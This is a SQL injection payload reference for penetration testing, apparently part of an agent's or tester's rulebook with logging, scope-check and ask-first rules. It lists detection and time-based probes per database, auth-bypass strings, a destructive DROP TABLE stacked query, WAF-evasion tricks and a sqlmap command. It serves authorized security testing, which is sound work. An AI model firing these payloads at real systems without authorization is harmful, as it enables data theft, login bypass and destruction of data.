# SQL Injection — Payload Reference

> Reference only. Log every payload to `payload-log.md` BEFORE sending.
> Redact credentials (CONTRACT.md §1 Rule 7).

## When to use
Any parameter, header, cookie, or JSON field that reaches a SQL backend.
Confirm with a manual probe before touching SQLMap.

## Detection probes
| Probe | Purpose |
|---|---|
| `'` | Error-based baseline |
| `''` | Balanced quote — does it behave differently? |
| `' AND '1'='1` | Boolean true |
| `' AND '1'='2` | Boolean false — differential |
| `' AND SLEEP(5)--` | Time-based (MySQL) |
| `'; WAITFOR DELAY '0:0:5'--` | Time-based (MSSQL) |
| `' AND 1=CAST(1 AS INT)--` | Error-based (MSSQL) |
| `' OR pg_sleep(5)--` | Time-based (PostgreSQL) |
| `' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--` | Time-based (Oracle) |

## Sub-classes
- **Union-based** — `ORDER BY n` to find column count, then `UNION SELECT`
- **Blind boolean** — differential true/false inference
- **Blind time-based** — SLEEP/WAITFOR/pg_sleep/DBMS_PIPE
- **Error-based** — force DB errors that leak data
- **Auth bypass** — `' OR '1'='1'--`, `admin'--`
- **Stacked queries** — `'; DROP TABLE--` (destructive — ask first, Rule 6)
- **Second-order** — payload stored then executed elsewhere

## Bypasses
- **Comment styles** — `--`, `#`, `/**/`, `-- -`
- **Whitespace** — `/**/`, `%09`, `%0a`, `%0d`
- **Encoding** — URL, double-URL, Unicode, hex
- **Case** — `SeLeCt`, `UnIoN`
- **Keyword splitting** — `UN/**/ION`, `SEL%45CT`
- **WAF evasion** — inline comments, alternate operators (`LIKE` vs `=`), `CHAR()` instead of quotes

## DB-specific notes
| DB | Time delay | Version | Comment |
|---|---|---|---|
| MySQL | `SLEEP(5)` | `@@version` | `-- ` (space required) |
| MSSQL | `WAITFOR DELAY '0:0:5'` | `@@version` | `--` |
| PostgreSQL | `pg_sleep(5)` | `version()` | `--` |
| Oracle | `DBMS_PIPE.RECEIVE_MESSAGE('a',5)` | `v$version` | `--` |
| SQLite | `randomblob(100000000)` | `sqlite_version()` | `--` |

## Tooling
- **Manual first.** SQLMap only after a manual hit confirms injectability.
- SQLMap: `sqlmap -u "<url>" --batch --level=3 --risk=2`
- Always scope-check before running (Rule 2). Log every run (Rule 4).

## References
- PayloadsAllTheThings — SQL Injection
- OWASP WSTG — WSTG-INPV-05
- PortSwigger SQLi labs (free, legal practice)
